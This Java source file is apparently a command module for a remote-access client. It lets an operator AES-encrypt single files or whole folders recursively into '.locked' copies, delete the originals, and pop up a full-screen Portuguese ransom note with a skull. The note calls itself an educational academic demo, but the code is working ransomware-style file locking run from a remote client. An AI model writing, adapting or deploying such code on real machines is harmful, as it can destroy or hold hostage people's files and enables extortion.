package br.com.introcdc.connect.client.commands.prank;

import br.com.introcdc.connect.client.command.ClientCommand;
import br.com.introcdc.connect.client.components.ClientFileComponents;

import javax.crypto.Cipher;
import javax.crypto.SecretKey;
import javax.crypto.SecretKeyFactory;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.PBEKeySpec;
import javax.crypto.spec.SecretKeySpec;
import javax.swing.*;
import java.awt.*;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.nio.charset.StandardCharsets;
import java.security.SecureRandom;
import java.security.spec.KeySpec;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.List;

public class ClientCommandEncryptFile extends ClientCommand {

    private static final String LOCKED_EXT = ".locked";
    private static final String MAGIC = "CONN";
    private static final int SALT_LEN = 16;
    private static final int IV_LEN = 12;
    private static final long MAX_FILE = 100 * 1024 * 1024;

    public ClientCommandEncryptFile() {
        super("encrypt", "decrypt");
    }

    @Override
    public void execute(String command, String input) throws Exception {
        if (input.isEmpty() || input.equalsIgnoreCase("help")) {
            msg("> Criptografia de Arquivos (AES-256-GCM)");
            msg("  encrypt <arquivo> <senha>        - Criptografa um arquivo");
            msg("  decrypt <arquivo.locked> <senha>  - Descriptografa um arquivo");
            msg("  encrypt folder <pasta> <senha>    - Criptografa toda uma pasta");
            msg("  decrypt folder <pasta> <senha>    - Descriptografa toda uma pasta");
            msg("  encrypt ransom                    - Exibe nota de resgate (demo)");
            return;
        }

        if (input.equalsIgnoreCase("ransom")) {
            showRansomNote();
            return;
        }

        boolean isDecrypt = command.equalsIgnoreCase("decrypt");
        boolean isFolder = input.startsWith("folder ");
        String remaining = isFolder ? input.substring(7) : input;

        int lastSpace = remaining.lastIndexOf(' ');
        if (lastSpace <= 0) {
            msg("Uso: " + command + (isFolder ? " folder" : "") + " <" + (isFolder ? "pasta" : "arquivo") + "> <senha>");
            return;
        }
        String targetPath = remaining.substring(0, lastSpace);
        String password = remaining.substring(lastSpace + 1);

        if (isFolder) {
            File folder = resolveFile(targetPath);
            if (!folder.exists() || !folder.isDirectory()) {
                msg("Pasta não encontrada: " + folder.getAbsolutePath());
                return;
            }

            List<File> files = listFiles(folder, isDecrypt);
            msg("> " + (isDecrypt ? "Descriptografando" : "Criptografando") + " " + files.size() + " arquivo(s) em " + folder.getAbsolutePath() + "...");

            int success = 0, fail = 0;
            for (File f : files) {
                try {
                    if (isDecrypt) decryptFile(f, password);
                    else encryptFile(f, password);
                    success++;
                } catch (Exception e) {
                    fail++;
                    msg("  Falha: " + f.getName() + " - " + e.getMessage());
                }
            }
            msg("> Concluído! Sucesso: " + success + ", Falhas: " + fail);
            return;
        }

        String filePath = targetPath;
        File file = resolveFile(filePath);

        if (!file.exists()) {
            msg("Arquivo não encontrado: " + file.getAbsolutePath());
            return;
        }

        if (file.length() > MAX_FILE) {
            msg("Arquivo muito grande (máx 100MB): " + file.length() / (1024 * 1024) + " MB");
            return;
        }

        try {
            if (isDecrypt) {
                decryptFile(file, password);
                msg("> Arquivo descriptografado: " + file.getName().replace(LOCKED_EXT, ""));
            } else {
                encryptFile(file, password);
                msg("> Arquivo criptografado: " + file.getName() + LOCKED_EXT);
            }
        } catch (Exception e) {
            msg("Erro: " + e.getMessage());
        }
    }

    private void encryptFile(File file, String password) throws Exception {
        SecureRandom sr = new SecureRandom();
        byte[] salt = new byte[SALT_LEN];
        byte[] iv = new byte[IV_LEN];
        sr.nextBytes(salt);
        sr.nextBytes(iv);

        SecretKey key = deriveKey(password, salt);
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.ENCRYPT_MODE, key, new GCMParameterSpec(128, iv));

        byte[] data;
        try (FileInputStream fis = new FileInputStream(file)) {
            data = new byte[(int) file.length()];
            int read = 0;
            while (read < data.length) {
                int r = fis.read(data, read, data.length - read);
                if (r == -1) break;
                read += r;
            }
        }

        byte[] encrypted = cipher.doFinal(data);

        File outFile = new File(file.getAbsolutePath() + LOCKED_EXT);
        try (FileOutputStream fos = new FileOutputStream(outFile)) {
            fos.write(MAGIC.getBytes(StandardCharsets.US_ASCII));
            fos.write(salt);
            fos.write(iv);
            fos.write(encrypted);
        }

        file.delete();
    }

    private void decryptFile(File file, String password) throws Exception {
        byte[] fileData;
        try (FileInputStream fis = new FileInputStream(file)) {
            fileData = new byte[(int) file.length()];
            int read = 0;
            while (read < fileData.length) {
                int r = fis.read(fileData, read, fileData.length - read);
                if (r == -1) break;
                read += r;
            }
        }

        String magic = new String(fileData, 0, 4, StandardCharsets.US_ASCII);
        if (!magic.equals(MAGIC)) {
            throw new Exception("Arquivo não é um arquivo .locked válido");
        }

        byte[] salt = Arrays.copyOfRange(fileData, 4, 4 + SALT_LEN);
        byte[] iv = Arrays.copyOfRange(fileData, 4 + SALT_LEN, 4 + SALT_LEN + IV_LEN);
        byte[] encrypted = Arrays.copyOfRange(fileData, 4 + SALT_LEN + IV_LEN, fileData.length);

        SecretKey key = deriveKey(password, salt);
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(Cipher.DECRYPT_MODE, key, new GCMParameterSpec(128, iv));

        byte[] decrypted = cipher.doFinal(encrypted);

        String outName = file.getName().endsWith(LOCKED_EXT)
                ? file.getName().substring(0, file.getName().length() - LOCKED_EXT.length())
                : file.getName() + ".decrypted";

        File outFile = new File(file.getParent(), outName);
        try (FileOutputStream fos = new FileOutputStream(outFile)) {
            fos.write(decrypted);
        }

        file.delete();
    }

    private SecretKey deriveKey(String password, byte[] salt) throws Exception {
        KeySpec spec = new PBEKeySpec(password.toCharArray(), salt, 65536, 256);
        SecretKeyFactory factory = SecretKeyFactory.getInstance("PBKDF2WithHmacSHA256");
        byte[] keyBytes = factory.generateSecret(spec).getEncoded();
        return new SecretKeySpec(keyBytes, "AES");
    }

    private File resolveFile(String path) {
        File f = new File(path);
        if (f.isAbsolute()) return f;
        return new File(ClientFileComponents.FOLDER, path);
    }

    private List<File> listFiles(File dir, boolean decryptMode) {
        List<File> result = new ArrayList<>();
        File[] files = dir.listFiles();
        if (files == null) return result;
        for (File f : files) {
            if (f.isFile() && f.length() <= MAX_FILE) {
                if (decryptMode && f.getName().endsWith(LOCKED_EXT)) result.add(f);
                else if (!decryptMode && !f.getName().endsWith(LOCKED_EXT)) result.add(f);
            } else if (f.isDirectory() && !f.getName().startsWith(".")) {
                result.addAll(listFiles(f, decryptMode));
            }
        }
        return result;
    }

    private void showRansomNote() {
        SwingUtilities.invokeLater(() -> {
            JFrame frame = new JFrame();
            frame.setUndecorated(true);
            frame.setAlwaysOnTop(true);
            frame.setDefaultCloseOperation(JFrame.DISPOSE_ON_CLOSE);

            Dimension screen = Toolkit.getDefaultToolkit().getScreenSize();
            int w = 700, h = 500;
            frame.setBounds(screen.width / 2 - w / 2, screen.height / 2 - h / 2, w, h);

            JPanel panel = new JPanel() {
                @Override
                protected void paintComponent(Graphics g) {
                    super.paintComponent(g);
                    Graphics2D g2 = (Graphics2D) g;
                    g2.setRenderingHint(RenderingHints.KEY_TEXT_ANTIALIASING, RenderingHints.VALUE_TEXT_ANTIALIAS_ON);

                    // Background
                    g2.setColor(new Color(30, 0, 0));
                    g2.fillRect(0, 0, getWidth(), getHeight());

                    // Red border pulse
                    g2.setColor(new Color(200, 0, 0));
                    g2.setStroke(new BasicStroke(4));
                    g2.drawRect(2, 2, getWidth() - 4, getHeight() - 4);

                    // Skull icon (small)
                    g2.setColor(new Color(200, 50, 50));
                    g2.fillOval(getWidth() / 2 - 30, 25, 60, 65);
                    g2.setColor(new Color(30, 0, 0));
                    g2.fillOval(getWidth() / 2 - 18, 42, 15, 18);
                    g2.fillOval(getWidth() / 2 + 3, 42, 15, 18);
                    int[] nxp = {getWidth() / 2 - 4, getWidth() / 2 + 4, getWidth() / 2};
                    int[] nyp = {62, 62, 72};
                    g2.fillPolygon(nxp, nyp, 3);

                    // Title
                    g2.setColor(new Color(255, 50, 50));
                    g2.setFont(new Font("Consolas", Font.BOLD, 36));
                    drawCentered(g2, "SEUS ARQUIVOS FORAM", getWidth() / 2, 130);
                    drawCentered(g2, "CRIPTOGRAFADOS!", getWidth() / 2, 170);

                    // Message
                    g2.setColor(new Color(220, 220, 220));
                    g2.setFont(new Font("Consolas", Font.PLAIN, 16));
                    int y = 220;
                    String[] lines = {
                            "Todos os seus documentos, fotos e dados foram",
                            "criptografados com AES-256-GCM.",
                            "",
                            "Para recuperar seus arquivos, você precisará da",
                            "senha de descriptografia.",
                            "",
                            "ESTE É APENAS UM DEMO EDUCACIONAL",
                            "Projeto acadêmico de Segurança da Informação"
                    };
                    for (String line : lines) {
                        drawCentered(g2, line, getWidth() / 2, y);
                        y += 24;
                    }

                    // Timer
                    g2.setColor(new Color(255, 80, 80));
                    g2.setFont(new Font("Consolas", Font.BOLD, 20));
                    drawCentered(g2, "Use 'decrypt' + senha para restaurar", getWidth() / 2, h - 40);
                }
            };
            frame.setContentPane(panel);
            frame.setVisible(true);

            Timer autoClose = new Timer(20000, e -> frame.dispose());
            autoClose.setRepeats(false);
            autoClose.start();

            frame.addMouseListener(new java.awt.event.MouseAdapter() {
                @Override
                public void mouseClicked(java.awt.event.MouseEvent e) { frame.dispose(); }
            });
        });
        msg("> Nota de resgate exibida (demo educacional).");
    }

    private static void drawCentered(Graphics2D g2, String text, int cx, int y) {
        FontMetrics fm = g2.getFontMetrics();
        g2.drawString(text, cx - fm.stringWidth(text) / 2, y);
    }
}
